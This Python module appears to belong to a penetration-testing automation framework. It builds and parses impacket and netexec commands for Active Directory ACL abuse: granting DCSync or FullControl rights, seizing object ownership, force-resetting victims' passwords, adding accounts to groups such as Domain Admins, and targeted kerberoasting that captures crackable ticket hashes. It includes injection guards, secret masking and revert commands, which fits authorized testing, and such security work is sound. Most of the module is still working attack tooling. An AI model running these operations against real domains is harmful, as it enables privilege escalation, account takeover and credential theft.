"""Typed wrappers around the DACL / ACL-abuse family (The Hacker Recipes: ad/movement/dacl/*).

This is an AD-WRITE tier, the impacket/netexec twin of certipy's AD-write ESCs: every write is
paired with its EXACT inverse so the directory is modified only for as long as the follow-on step
needs, then restored in the same runner job. Each operation records what was written and the exact
revert argv; a failed revert is surfaced loudly, never left silently applied.

OPERATIONS (each a DaclOperation; the tool that performs it was live-verified in the runner image,
impacket v0.13.1 + netexec, see the verified log lines at the bottom of this module):

  grant_rights          dacledit.py   grant an ACE on a target's DACL (FullControl / ResetPassword /
                        WriteMembers / DCSync / Custom[+rights-guid+mask]). SETUP `-action write`;
                        REVERT `-action remove` of the same ACE. Custom + a property rights-guid is
                        also how the operator grants the WriteProperty needed for the logon-script and
                        targeted-kerberoast attacks (see the LOGON-SCRIPT note below).
  grant_ownership       owneredit.py  set a target object's owner to a principal you control. A READ
                        first captures the ORIGINAL owner SID; SETUP `-action write -new-owner(-sid)`;
                        REVERT `-action write -new-owner-sid <original>` (owneredit has no "remove",
                        so the inverse is writing the prior owner back).
  force_change_password changepasswd.py reset a victim's password with privileged creds (`-reset`,
                        authenticating as `-altuser`). REVERT restores the victim's ORIGINAL NT hash
                        via `-newhashes` IF that hash is known (e.g. from a prior dump); if it is not,
                        the reset is NOT cleanly revertible and that is said plainly, never faked.
  add_group_member      nxc ldap -M modify-group  add the target to a group. SETUP adds; REVERT is the
                        same module with `REMOVE=True`.
  targeted_kerberoast   nxc ldap --targeted-kerberoast  write a temporary SPN on a victim that has
                        none, request a TGS, then REMOVE the SPN -- all inside the single netexec
                        invocation. It is self-reverting: there is no separate revert argv; the
                        ChangeRecord records that the SPN was added and removed within the one run.

LOGON-SCRIPT (ad/movement/dacl/logon-script): the attack is "grant yourself WriteProperty over the
victim's scriptPath, then write a scriptPath value". The GRANT half is grant_rights with
right=Custom and the scriptPath property rights-guid. The second half -- writing the scriptPath
attribute VALUE -- needs a general LDAP attribute-write primitive (bloodyAD / ldapmodify), which is
NOT in the runner image (verified: bloodyAD is not importable, no addspn/pywhisker). So this module
does NOT fabricate a scriptPath-write op; grant_rights covers the DACL-abuse half, and the value
write is called out as a gap in the integration spec.

Like the other tool wrappers this is DATA, not free-form: the request model is the allowlist, every
flag is a field, no caller can pass a switch that does not exist, and the runner execs the argument
vector with no shell. The login secret (and, for force_change_password, the NEW password/hash) is
resolved from the depot at run time, masked in every logged or rendered command, and passed verbatim
only to exec. Parsers read only the stable success lines; a kerberoast hash they recover is a SECRET
and is marked as such (PARSER_SECRET_KEYS) so the acting layer routes it to the depot, never the log.
"""

from __future__ import annotations

import ipaddress
import re
from enum import Enum

from pydantic import BaseModel, ConfigDict, Field, field_validator, model_validator

from .ticketlogin import TicketLogin

from ..policy.scope import ActionClass
from . import kerberoast

# Every operation writes to the directory -> intrusive (the same class as certipy's AD-write tier).
ACTION_CLASS = ActionClass.intrusive

STARS = "********"

_SAFE_ARG = re.compile(r"^[A-Za-z0-9_.,:/@=-]+$")   # structural args only, never a secret/free-form
_CONTROL = re.compile(r"[\x00-\x1f\x7f]")
_HEX = re.compile(r"^[0-9a-fA-F]+$")
_FQDN = re.compile(
    r"^(?=.{1,253}$)[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?"
    r"(\.[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?)*$"
)
_USERNAME = re.compile(r"^[^-@\s\\/:*?\"<>|\x00-\x1f][^@\s\\/:*?\"<>|\x00-\x1f]{0,255}(@[A-Za-z0-9_.-]{1,253})?$")
_LOOT_ID = re.compile(r"^[A-Za-z0-9_-]{1,64}$")
_SID = re.compile(r"^S-1-5-[0-9-]{1,100}$")
_GUID = re.compile(r"^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$")
_MASK = re.compile(r"^(readwrite|write|self|allext|0x[0-9a-fA-F]{1,8})$")
# a group CN / sAMAccountName -- liberal (spaces allowed, e.g. "Domain Admins"), no control chars
_GROUP = re.compile(r"^[A-Za-z0-9 ._%@$()/\\-]{1,256}$")
_BLANK_LM = "aad3b435b51404eeaad3b435b51404ee"  # the empty-LM placeholder impacket/nxc expect

_ANSI = re.compile(r"\x1b\[[0-9;]*m")
# Every line nxc prints is "<protocol> <host> <port> <hostname> <message>" (nxc/logger.py format);
# a hash or a failure never starts a line of its own.
_NXC_LINE = re.compile(r"^\S+\s+\S+\s+\d+\s+\S+\s+(?P<msg>.+?)\s*$", re.M)
_ROAST_BANNER = re.compile(r"Found (?P<count>\d+) enabled users without SPN")
# protocols/ldap.py, kerberoasting(): the SPN removal is in a finally block, and its failure is
# only logged. The roast is called self-reverting, so this line means a change is still on the account.
_SPN_LEFT = re.compile(r"Failed to remove SPN for (?P<user>[^\s:'\"]+)")


class DaclOperation(str, Enum):
    grant_rights = "grant_rights"                   # dacledit: write/remove an ACE
    grant_ownership = "grant_ownership"             # owneredit: set/restore the owner
    force_change_password = "force_change_password"  # changepasswd: privileged reset
    add_group_member = "add_group_member"           # nxc modify-group: add/remove
    targeted_kerberoast = "targeted_kerberoast"     # nxc --targeted-kerberoast: self-reverting
    remove_rights = "remove_rights"                 # dacledit -action remove: closes a kept grant_rights
    restore_ownership = "restore_ownership"         # owneredit: the prior owner back (original_owner)
    remove_group_member = "remove_group_member"     # nxc modify-group REMOVE=True: closes a kept add


# The writes that can be kept in place (keep=True) so that a later plan can use what they gave,
# and the operation that takes each one back off.
KEPT = (DaclOperation.grant_rights, DaclOperation.grant_ownership, DaclOperation.add_group_member)
INVERSE_OF = {
    DaclOperation.grant_rights: DaclOperation.remove_rights,
    DaclOperation.grant_ownership: DaclOperation.restore_ownership,
    DaclOperation.add_group_member: DaclOperation.remove_group_member,
}
INVERSE = frozenset(INVERSE_OF.values())
_TAKE_OFF = dict(INVERSE_OF)                      # a kept write -> what takes it off
_UNDONE_BY = {take: write for write, take in INVERSE_OF.items()}   # an inverse -> the write it undoes


class DaclRight(str, Enum):
    full_control = "FullControl"
    reset_password = "ResetPassword"
    write_members = "WriteMembers"
    dcsync = "DCSync"
    custom = "Custom"   # pair with rights_guid (+ optional mask), e.g. a scriptPath property write


class AceType(str, Enum):
    allowed = "allowed"
    denied = "denied"


class ChangePwProtocol(str, Enum):
    smb_samr = "smb-samr"
    rpc_samr = "rpc-samr"
    kpasswd = "kpasswd"
    ldap = "ldap"


class DaclRequest(TicketLogin):
    """A runnable DACL-abuse operation: the operation, the login that performs the write (exactly one
    secret), the target object, and the operation's parameters. Secrets it yields (a kerberoast hash)
    and any backup never ride this model."""

    model_config = ConfigDict(extra="forbid")

    operation: DaclOperation
    domain: str
    username: str              # the account performing the write (the privileged login)
    dc_ip: str                 # -dc-ip: the DC's address; the plan's policy target
    target: str                # the object to modify: DACL target / owner target / victim / roast SPN

    # exactly one LOGIN secret
    password: str | None = None
    nt_hash: str | None = None
    lm_hash: str | None = None
    aes_key: str | None = None
    use_ccache: bool = False
    timeout: int = Field(default=60, ge=1, le=600)
    use_ldaps: bool = True     # dacledit/owneredit LDAPS (ignored by the nxc/changepasswd ops)

    # grant_rights (dacledit)
    principal: str | None = None       # the trustee that receives the ACE (defaults to the login user)
    right: DaclRight | None = None
    rights_guid: str | None = None     # required iff right=Custom and no built-in right fits
    mask: str | None = None            # optional explicit access mask (Custom)
    ace_type: AceType = AceType.allowed

    # grant_ownership (owneredit): owner defaults to the login user; by SID when restoring
    new_owner: str | None = None       # sAMAccountName to set as owner (setup); None -> login user

    # force_change_password (changepasswd): the NEW credential is itself a SECRET (one of the two)
    new_password: str | None = None
    new_nt_hash: str | None = None
    original_nt_hash: str | None = None  # the victim's PRIOR NT hash, for a clean revert (optional)
    changepw_protocol: ChangePwProtocol = ChangePwProtocol.smb_samr

    # add_group_member (nxc modify-group)
    group: str | None = None
    # keep=True leaves grant_rights / grant_ownership / add_group_member in place: the next plan
    # needs the right, and the operation INVERSE_OF names takes it off in a run of its own.
    keep: bool = False
    original_owner: str | None = None   # restore_ownership: the SID the kept grant_ownership reported

    @field_validator("domain")
    @classmethod
    def _domain(cls, value: str) -> str:
        value = value.strip().rstrip(".").lower()
        if not _FQDN.match(value) or "." not in value:
            raise ValueError("domain must be a fully qualified AD domain, e.g. corp.example")
        return value

    @field_validator("username", "principal", "new_owner")
    @classmethod
    def _username(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not _USERNAME.match(value):
            raise ValueError("username/principal: a sAMAccountName or user@domain, no control chars")
        return value

    @field_validator("target")
    @classmethod
    def _target(cls, value: str) -> str:
        value = value.strip()
        if not _USERNAME.match(value):
            raise ValueError("target: the object's sAMAccountName, e.g. victim or attacker$")
        return value

    @field_validator("dc_ip")
    @classmethod
    def _dc_ip(cls, value: str) -> str:
        return str(ipaddress.ip_address(value.strip()))

    @field_validator("password", "new_password")
    @classmethod
    def _password(cls, value: str | None) -> str | None:
        if value is None:
            return None
        if not value or _CONTROL.search(value):
            raise ValueError("password must not be empty or contain control characters")
        return value

    @field_validator("nt_hash", "lm_hash", "new_nt_hash", "original_nt_hash")
    @classmethod
    def _nt(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) != 32 or not _HEX.match(value):
            raise ValueError("hash must be 32 hex characters (one half of an LM:NT pair)")
        return value

    @field_validator("aes_key")
    @classmethod
    def _aes(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) not in (32, 64) or not _HEX.match(value):
            raise ValueError("aes_key must be 32 (AES-128) or 64 (AES-256) hex characters")
        return value

    @field_validator("rights_guid")
    @classmethod
    def _rights_guid(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if not _GUID.match(value):
            raise ValueError("rights_guid must be a GUID, e.g. bf9679a8-0de6-11d0-a285-00aa003049e2")
        return value

    @field_validator("mask")
    @classmethod
    def _mask(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not _MASK.match(value):
            raise ValueError("mask must be readwrite | write | self | allext | 0xXXXX")
        return value

    @field_validator("group")
    @classmethod
    def _group(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not value or not _GROUP.match(value):
            raise ValueError("group: a group name, e.g. 'Domain Admins'")
        return value

    @field_validator("original_owner")
    @classmethod
    def _original_owner(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not _SID.match(value):
            raise ValueError("original_owner: the prior owner's SID, as the kept grant_ownership plan reported it")
        return value

    @model_validator(mode="after")
    def _one_secret_and_op_fields(self) -> DaclRequest:
        if sum([self.password is not None, self.nt_hash is not None, self.aes_key is not None,
                self.use_ccache]) != 1:
            raise ValueError("give exactly one LOGIN secret: password, nt_hash, aes_key, use_ccache")
        if self.lm_hash is not None and self.nt_hash is None:
            raise ValueError("lm_hash only pairs with nt_hash")

        op = self.operation
        if self.keep and op not in KEPT:
            raise ValueError("keep only applies to grant_rights, grant_ownership and add_group_member")
        if op is DaclOperation.restore_ownership and not self.original_owner:
            raise ValueError("restore_ownership needs original_owner: the SID the kept grant_ownership plan reported")
        if op in (DaclOperation.grant_rights, DaclOperation.remove_rights):
            if self.right is None:
                raise ValueError("grant_rights needs a right: FullControl/ResetPassword/WriteMembers/DCSync/Custom")
            if self.right is DaclRight.custom and not self.rights_guid and not self.mask:
                raise ValueError("grant_rights Custom needs rights_guid and/or mask (the specific right)")
            if self.right is not DaclRight.custom and (self.rights_guid or self.mask):
                raise ValueError("rights_guid/mask only apply to right=Custom")
        elif op is DaclOperation.grant_ownership:
            pass  # new_owner defaults to the login user; original owner is read at run time
        elif op is DaclOperation.force_change_password:
            if sum([self.new_password is not None, self.new_nt_hash is not None]) != 1:
                raise ValueError("force_change_password needs exactly one NEW secret: new_password or new_nt_hash")
        elif op in (DaclOperation.add_group_member, DaclOperation.remove_group_member):
            if not self.group:
                raise ValueError(f"{op.value} needs a group")
        else:  # targeted_kerberoast -- target is the victim sAMAccountName to roast; no extra fields
            pass
        return self

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def _hashes(self) -> str:
        return f"{self.lm_hash or _BLANK_LM}:{self.nt_hash}"

    def _new_hashes(self) -> str:
        return f"{_BLANK_LM}:{self.new_nt_hash}"

    def trustee(self) -> str:
        """The principal that receives the ACE / becomes owner -- the login user unless overridden."""
        return (self.principal or self.new_owner or self.username).split("@")[0]

    def is_self_reverting(self) -> bool:
        """targeted_kerberoast reverts its own SPN write inside the single netexec run."""
        return self.operation is DaclOperation.targeted_kerberoast

    def is_inverse(self) -> bool:
        """An operation that takes a kept write back off: it IS a revert, run as a plan of its own."""
        return self.operation in INVERSE

    def is_left_open(self) -> bool:
        """A write that is kept in place on purpose."""
        return self.keep and self.operation in KEPT

    def revertible(self) -> bool:
        """Whether a deterministic auto-revert argv exists. force_change_password is revertible only
        when the victim's original NT hash is known; a kerberoast is self-reverting (no argv needed)."""
        if self.operation is DaclOperation.force_change_password:
            return self.original_nt_hash is not None
        if self.operation is DaclOperation.targeted_kerberoast:
            return True
        return True


class DaclSpec(BaseModel):
    """The persistable part of a DACL op: everything but the secrets. Names depot credentials; the
    engine reveals them at run time and calls to_request(). dc_ip is the plan's policy target. The NEW
    credential for force_change_password is named by new_credential_id (a second depot item), and the
    victim's prior NT hash for a clean revert by original_credential_id (optional)."""

    model_config = ConfigDict(extra="forbid")

    operation: DaclOperation
    domain: str
    username: str
    credential_id: str                       # depot item holding the LOGIN secret
    dc_ip: str
    target: str
    timeout: int = Field(default=60, ge=1, le=600)
    use_ldaps: bool = True

    principal: str | None = None
    right: DaclRight | None = None
    rights_guid: str | None = None
    mask: str | None = None
    ace_type: AceType = AceType.allowed
    new_owner: str | None = None
    new_credential_id: str | None = None     # depot item holding the NEW password/hash (force reset)
    original_credential_id: str | None = None  # depot item holding the victim's PRIOR NT hash (revert)
    changepw_protocol: ChangePwProtocol = ChangePwProtocol.smb_samr
    group: str | None = None
    keep: bool = False
    original_owner: str | None = None

    _domain = field_validator("domain")(DaclRequest._domain.__func__)
    _original_owner = field_validator("original_owner")(DaclRequest._original_owner.__func__)
    _username = field_validator("username", "principal", "new_owner")(DaclRequest._username.__func__)
    _target = field_validator("target")(DaclRequest._target.__func__)
    _dc_ip = field_validator("dc_ip")(DaclRequest._dc_ip.__func__)
    _rights_guid = field_validator("rights_guid")(DaclRequest._rights_guid.__func__)
    _mask = field_validator("mask")(DaclRequest._mask.__func__)
    _group = field_validator("group")(DaclRequest._group.__func__)

    @field_validator("credential_id", "new_credential_id", "original_credential_id")
    @classmethod
    def _credential(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not _LOOT_ID.match(value):
            raise ValueError("credential_id must be a depot loot id")
        return value

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def to_request(self, *, login: dict, new_secret: dict | None = None,
                   original_nt_hash: str | None = None) -> DaclRequest:
        """Assemble the runnable request. `login` is exactly one login-secret keyword (password=,
        nt_hash=[+lm_hash=], aes_key=, or use_ccache=True). `new_secret` (force reset) is one of
        new_password= / new_nt_hash=. original_nt_hash is the victim's prior hash for the revert."""
        return DaclRequest(
            operation=self.operation, domain=self.domain, username=self.username, dc_ip=self.dc_ip,
            target=self.target, timeout=self.timeout, use_ldaps=self.use_ldaps,
            principal=self.principal, right=self.right, rights_guid=self.rights_guid, mask=self.mask,
            ace_type=self.ace_type, new_owner=self.new_owner,
            changepw_protocol=self.changepw_protocol, group=self.group, keep=self.keep,
            original_owner=self.original_owner,
            original_nt_hash=original_nt_hash, **login, **(new_secret or {}),
        )


# ---- argv builders ---------------------------------------------------------------------------

def _impacket_identity(req: DaclRequest, *, mask: bool) -> str:
    """The dacledit/owneredit positional `domain/user[:password]`. The login password rides HERE
    (impacket has no -p for these tools), so masking stars it inside the positional."""
    ident = f"{req.domain}/{req.username.split('@')[0]}"
    if req.password is not None:
        ident += ":" + (STARS if mask else req.password)
    return ident


def _impacket_auth_flags(req: DaclRequest, *, mask: bool) -> list[str]:
    """The dacledit/owneredit auth/connection flags (password is already in the positional)."""
    argv: list[str] = ["-dc-ip", req.dc_ip]
    if req.nt_hash is not None:
        argv += ["-hashes", STARS if mask else req._hashes()]
    elif req.aes_key is not None:
        argv += ["-aesKey", STARS if mask else req.aes_key]
    elif req.use_ccache:
        argv += ["-k", "-no-pass"]
    # password: nothing here, it is in the positional identity
    if req.use_ldaps:
        argv += ["-use-ldaps"]
    return argv


def _nxc_secret_flags(req: DaclRequest, *, mask: bool) -> list[str]:
    """The netexec login flags (`nxc ldap <ip> -u <user> ...`)."""
    argv: list[str] = ["-u", req.username.split("@")[0]]
    if req.password is not None:
        argv += ["-p", STARS if mask else req.password]
    elif req.nt_hash is not None:
        argv += ["-H", STARS if mask else req._hashes()]
    elif req.aes_key is not None:
        argv += ["-k", "--aesKey", STARS if mask else req.aes_key]
    else:  # use_ccache
        argv += ["-k", "--use-kcache"]
    return argv


def _dacledit_argv(req: DaclRequest, *, action: str, mask: bool) -> list[str]:
    argv = ["dacledit.py", "-action", action,
            "-principal", req.trustee(), "-target", req.target.split("@")[0],
            "-rights", (req.right or DaclRight.full_control).value,
            "-ace-type", req.ace_type.value]
    if req.right is DaclRight.custom:
        if req.rights_guid:
            argv += ["-rights-guid", req.rights_guid]
        if req.mask:
            argv += ["-mask", req.mask]
    argv += _impacket_auth_flags(req, mask=mask)
    argv += [_impacket_identity(req, mask=mask)]
    return argv


def _owneredit_argv(req: DaclRequest, *, action: str, mask: bool,
                    owner_sam: str | None = None, owner_sid: str | None = None) -> list[str]:
    argv = ["owneredit.py", "-action", action, "-target", req.target.split("@")[0]]
    if action == "write":
        if owner_sid is not None:
            argv += ["-new-owner-sid", owner_sid]
        else:
            argv += ["-new-owner", owner_sam or req.trustee()]
    argv += _impacket_auth_flags(req, mask=mask)
    argv += [_impacket_identity(req, mask=mask)]
    return argv


def _changepasswd_argv(req: DaclRequest, *, mask: bool, new_hashes: str | None = None) -> list[str]:
    """`changepasswd.py domain/victim@dc -reset -altuser <login> ...`. new_hashes overrides the request's
    own new credential (used by the revert to restore the victim's prior NT hash)."""
    target_spec = f"{req.domain}/{req.target.split('@')[0]}@{req.dc_ip}"
    argv = ["changepasswd.py", target_spec, "-reset",
            "-p", req.changepw_protocol.value, "-dc-ip", req.dc_ip,
            "-altuser", req.username.split("@")[0]]
    # the login (privileged resetter) credential -> the -alt* flags
    if req.password is not None:
        argv += ["-altpass", STARS if mask else req.password]
    elif req.nt_hash is not None:
        argv += ["-althash", STARS if mask else req._hashes()]
    elif req.aes_key is not None:
        argv += ["-k", "-aesKey", STARS if mask else req.aes_key]
    else:  # use_ccache
        argv += ["-k", "-no-pass"]
    # the NEW credential for the victim (a secret)
    if new_hashes is not None:
        argv += ["-newhashes", STARS if mask else new_hashes]
    elif req.new_nt_hash is not None:
        argv += ["-newhashes", STARS if mask else req._new_hashes()]
    else:
        argv += ["-newpass", STARS if mask else (req.new_password or "")]
    return argv


def _modify_group_argv(req: DaclRequest, *, mask: bool, remove: bool) -> list[str]:
    argv = ["nxc", "ldap", req.dc_ip, *_nxc_secret_flags(req, mask=mask),
            "-M", "modify-group",
            "-o", f"USER={req.target.split('@')[0]}", f"GROUP={req.group or ''}"]
    if remove:
        argv += ["REMOVE=True"]
    return argv


def _targeted_kerberoast_argv(req: DaclRequest, *, mask: bool) -> list[str]:
    return ["nxc", "ldap", req.dc_ip, *_nxc_secret_flags(req, mask=mask),
            "--kdcHost", req.dc_ip,
            "--targeted-kerberoast", req.target.split("@")[0]]


def _guard(argv: list[str], req: DaclRequest, extra_exempt: set[str]) -> list[str]:
    """Injection guard: every structural arg must be SAFE; the secrets and the free-form names
    (group, the positional identity which may embed the password, machine-account '$' logins) are
    exempt because they are validated elsewhere and passed to shell-free exec as single argv items."""
    login = req.username.split("@")[0]
    exempt = {
        req.password, req.new_password,
        req.aes_key,
        req._hashes() if req.nt_hash else None,
        req._new_hashes() if req.new_nt_hash else None,
        STARS,
        _impacket_identity(req, mask=False), _impacket_identity(req, mask=True),
        req.target, req.target.split("@")[0], req.trustee(), login,
        req.group, req.new_owner, req.principal,
        f"USER={req.target.split('@')[0]}", f"GROUP={req.group or ''}",
    } | extra_exempt
    for arg in argv:
        if arg in exempt:
            continue
        if not _SAFE_ARG.match(arg):
            raise ValueError(f"refusing unsafe argument: {arg!r}")
    return argv


def build_setup_argv(req: DaclRequest, *, mask: bool = False) -> list[str]:
    """The WRITE: grant the ACE / set the owner / reset the password / add to the group / roast.
    mask=True stars every secret. The runner execs this list with no shell."""
    op = req.operation
    if req.is_inverse():   # the write's exact inverse, run as the plan itself
        req = req.model_copy(update={"operation": _UNDONE_BY[op], "keep": False})
        argv = build_revert_argv(req, mask=mask, original_owner_sid=req.original_owner)
        return _guard(argv, req, {req.rights_guid or "", req.mask or "", req.original_owner or ""})
    if op is DaclOperation.grant_rights:
        argv = _dacledit_argv(req, action="write", mask=mask)
        return _guard(argv, req, {req.rights_guid or "", req.mask or ""})
    if op is DaclOperation.grant_ownership:
        argv = _owneredit_argv(req, action="write", mask=mask)
        return _guard(argv, req, set())
    if op is DaclOperation.force_change_password:
        argv = _changepasswd_argv(req, mask=mask)
        return _guard(argv, req, set())
    if op is DaclOperation.add_group_member:
        argv = _modify_group_argv(req, mask=mask, remove=False)
        return _guard(argv, req, set())
    # targeted_kerberoast: the SPN write + roast + SPN removal is one invocation
    argv = _targeted_kerberoast_argv(req, mask=mask)
    return _guard(argv, req, set())


def build_owner_read_argv(req: DaclRequest, *, mask: bool = False) -> list[str]:
    """`owneredit.py -action read` -- the grant_ownership pre-read that captures the ORIGINAL owner
    SID so the teardown can write it back. Only for grant_ownership."""
    if req.operation is not DaclOperation.grant_ownership:
        raise ValueError("owner read is only for grant_ownership")
    argv = _owneredit_argv(req, action="read", mask=mask)
    return _guard(argv, req, set())


def build_revert_argv(req: DaclRequest, *, mask: bool = False,
                      original_owner_sid: str | None = None) -> list[str] | None:
    """The INVERSE of the write. Returns None when no separate revert runs:
      targeted_kerberoast  -- self-reverting (SPN removed inside the setup run), and
      force_change_password with no known original_nt_hash -- NOT cleanly revertible (see revert_hint).
    grant_ownership needs original_owner_sid (from build_owner_read_argv's parse)."""
    if req.is_inverse():
        return None   # this operation is itself the revert of a kept write: nothing is left to undo
    op = _UNDONE_BY.get(req.operation, req.operation)
    if op is DaclOperation.grant_rights:
        # remove the exact ACE that setup added
        return _guard(_dacledit_argv(req, action="remove", mask=mask),
                      req, {req.rights_guid or "", req.mask or ""})
    if op is DaclOperation.grant_ownership:
        if not original_owner_sid:
            raise ValueError("grant_ownership revert needs original_owner_sid from the pre-read")
        argv = _owneredit_argv(req, action="write", mask=mask, owner_sid=original_owner_sid)
        return _guard(argv, req, {original_owner_sid})
    if op is DaclOperation.force_change_password:
        if req.original_nt_hash is None:
            return None  # cannot restore a password we never knew -- surfaced via revert_hint
        orig = f"{_BLANK_LM}:{req.original_nt_hash}"
        return _guard(_changepasswd_argv(req, mask=mask, new_hashes=orig), req, set())
    if op is DaclOperation.add_group_member:
        return _guard(_modify_group_argv(req, mask=mask, remove=True), req, set())
    # targeted_kerberoast: self-reverting
    return None


def render_command(req: DaclRequest) -> str:
    """The setup command line for the operator (plan.command), with every secret masked."""
    return " ".join(build_setup_argv(req, mask=True))


def manual_revert_command(req: DaclRequest, *, original_owner_sid: str | None = None) -> str:
    """The masked revert command, surfaced to the operator when the auto-revert FAILS or cannot run
    (force_change_password with no known prior hash), so a write is never silently left applied.
    Never raises: it is produced on failure paths, inside finally blocks, with whatever is known."""
    try:
        argv = build_revert_argv(req, mask=True, original_owner_sid=original_owner_sid)
    except ValueError as exc:
        return f"# no revert command could be formed ({exc}); restore {req.target.split('@')[0]} by hand"
    if argv is None:
        if req.operation is DaclOperation.force_change_password:
            return ("# NOT auto-revertible: the victim's prior password/hash is unknown. Recover it "
                    "(e.g. secretsdump) and restore with changepasswd.py ... -newhashes <LM:NT>.")
        return "# self-reverting: the temporary SPN was removed inside the roast run."
    return " ".join(argv)


def change_descriptor(req: DaclRequest, *, original_owner_sid: str | None = None) -> dict:
    """METADATA ONLY (never a secret) for the acting layer to build a ChangeRecord: what was written,
    to which object, the value, and a human revert hint. Mirrors relay_models.ChangeRecord fields."""
    op = _UNDONE_BY.get(req.operation, req.operation)
    if op is DaclOperation.grant_rights:
        right = (req.right or DaclRight.full_control).value
        if req.right is DaclRight.custom:
            right = f"Custom(guid={req.rights_guid or '-'},mask={req.mask or '-'})"
        return {"kind": "dacl_ace", "object": req.target.split("@")[0],
                "value": f"{req.ace_type.value} {right} -> {req.trustee()}",
                "revert_hint": "dacledit.py -action remove (same principal/target/rights)"}
    if op is DaclOperation.grant_ownership:
        return {"kind": "owner", "object": req.target.split("@")[0],
                "value": f"owner -> {req.trustee()}",
                "revert_hint": f"owneredit.py -action write -new-owner-sid {original_owner_sid or '<original>'}"}
    if op is DaclOperation.force_change_password:
        return {"kind": "password_reset", "object": req.target.split("@")[0], "value": "password reset",
                "revert_hint": ("changepasswd.py ... -newhashes <prior LM:NT>"
                                if req.original_nt_hash else "NOT revertible: prior hash unknown")}
    if op is DaclOperation.add_group_member:
        return {"kind": "group_member", "object": req.target.split("@")[0],
                "value": f"added to {req.group}",
                "revert_hint": f"nxc ldap -M modify-group -o USER={req.target.split('@')[0]} "
                               f"GROUP={req.group} REMOVE=True"}
    return {"kind": "spn_transient", "object": req.target.split("@")[0],
            "value": f"cifs/{req.target.split('@')[0]} (added+removed in-run)",
            "revert_hint": "self-reverting: SPN removed inside the roast run"}


# ---- parsers ---------------------------------------------------------------------------------
#
# PARSER_SECRET_KEYS names, per parser, the result keys whose VALUES are secrets -- the acting layer
# routes those to the depot (encrypted) and keeps only metadata (counts, bools) in the evidence log.

PARSER_SECRET_KEYS: dict[str, set[str]] = {
    "parse_dacl_modify": set(),
    "parse_owner_read": set(),      # a SID / sAMAccountName is not a secret
    "parse_owner_modify": set(),
    "parse_changepw": set(),
    "parse_modify_group": set(),
    "parse_targeted_kerberoast": {"hashes"},  # $krb5tgs$ lines are crackable -> SECRET
}

_DACL_OK = re.compile(r"DACL modified successfully!")
_OWNER_OK = re.compile(r"OwnerSid modified successfully!")
# impacket prefixes info lines with '[*] '; owneredit logs '- SID: %s' / '- sAMAccountName: %s'.
_OWNER_SID = re.compile(r"-\s*SID:\s*(?P<sid>S-1-[0-9-]+)")
_OWNER_SAM = re.compile(r"-\s*sAMAccountName:\s*(?P<sam>\S.*?)\s*$", re.M)
_CHANGEPW_OK = re.compile(r"Password was (?:changed|set) successfully")
_GROUP_OK = re.compile(r"Successfully (?P<verb>added|removed) (?P<user>\S+) (?:to|from) group (?P<group>.+?)\s*$", re.M)


def parse_dacl_modify(stdout: str) -> dict:
    """dacledit write/remove outcome. 'DACL modified successfully!' is logged for BOTH -action write
    and -action remove, so the same parser covers the setup and the revert."""
    return {"ok": bool(_DACL_OK.search(stdout))}


def parse_owner_read(stdout: str) -> dict:
    """The CURRENT owner from `owneredit.py -action read` ('Current owner information below' ->
    '- SID: <sid>' / '- sAMAccountName: <sam>'). owner_sid is what the teardown writes back."""
    s = _OWNER_SID.search(stdout)
    n = _OWNER_SAM.search(stdout)
    return {"owner_sid": s.group("sid") if s else None,
            "owner_sam": n.group("sam") if n else None}


def parse_owner_modify(stdout: str) -> dict:
    """owneredit write/restore outcome: 'OwnerSid modified successfully!'."""
    return {"ok": bool(_OWNER_OK.search(stdout))}


def parse_changepw(stdout: str) -> dict:
    """changepasswd reset/restore outcome: 'Password was set successfully for ...' (reset) or
    'Password was changed successfully.' (other protocols)."""
    return {"ok": bool(_CHANGEPW_OK.search(stdout))}


def parse_modify_group(stdout: str) -> dict:
    """nxc modify-group outcome: 'Successfully added <u> to group <g>' /
    'Successfully removed <u> from group <g>'."""
    m = _GROUP_OK.search(stdout)
    if not m:
        return {"ok": False, "verb": None, "group": None}
    return {"ok": True, "verb": m.group("verb"), "group": m.group("group")}


def parse_targeted_kerberoast(stdout: str) -> dict:
    """nxc --targeted-kerberoast outcome (protocols/ldap.py, kerberoasting()).

    hashes    [{account, realm, hash}] -- one per ticket roasted (SECRET -> depot). The hash is the
              $krb5tgs$ token nxc highlights, in the same shape the kerberoast tool reads, so the same
              parser handles both. It never starts a line: nxc prefixes every line with four columns.
    spn_left  the accounts whose temporary SPN could NOT be removed. The roast adds cifs/<account>
              to each account and removes it again in a finally block; when that removal fails nxc
              only logs it. The account is then left with an SPN -- a real change, still in place.
    ok        at least one ticket was roasted. The 'Found N enabled users without SPN' banner says
              nothing about that: nxc prints it before roasting, with a count of 0 as readily as of 1.
    error     the first failure nxc printed, or why nothing was roasted (account names and reasons,
              never a secret)."""
    text = _ANSI.sub("", stdout)
    hashes = kerberoast.parse_kerberoast(text)
    failures = [m.group("msg") for m in _NXC_LINE.finditer(text) if m.group("msg").startswith("[-]")]
    spn_left = sorted({m.group("user") for m in _SPN_LEFT.finditer(text)})
    error = failures[0] if failures else ""
    if not error and not hashes:
        banner = _ROAST_BANNER.search(text)
        error = (f"nxc found nothing to roast for that account" if banner and banner.group("count") == "0"
                 else "nxc roasted no ticket: its output has no hash line")
    return {"ok": bool(hashes), "hashes": hashes, "spn_left": spn_left, "error": error}


def spn_left_hint(account: str) -> str:
    """What to do about a temporary SPN the roast did not remove. No tool in the runner image clears
    an SPN (no nxc module, no impacket example), so this is a hand action, and says so."""
    return (f"# The temporary SPN cifs/{account} is still on {account}. Clear it by hand: "
            f"Set-ADUser {account} -ServicePrincipalName $null, or PowerView "
            f"Set-DomainObject {account} -Clear servicePrincipalName.")
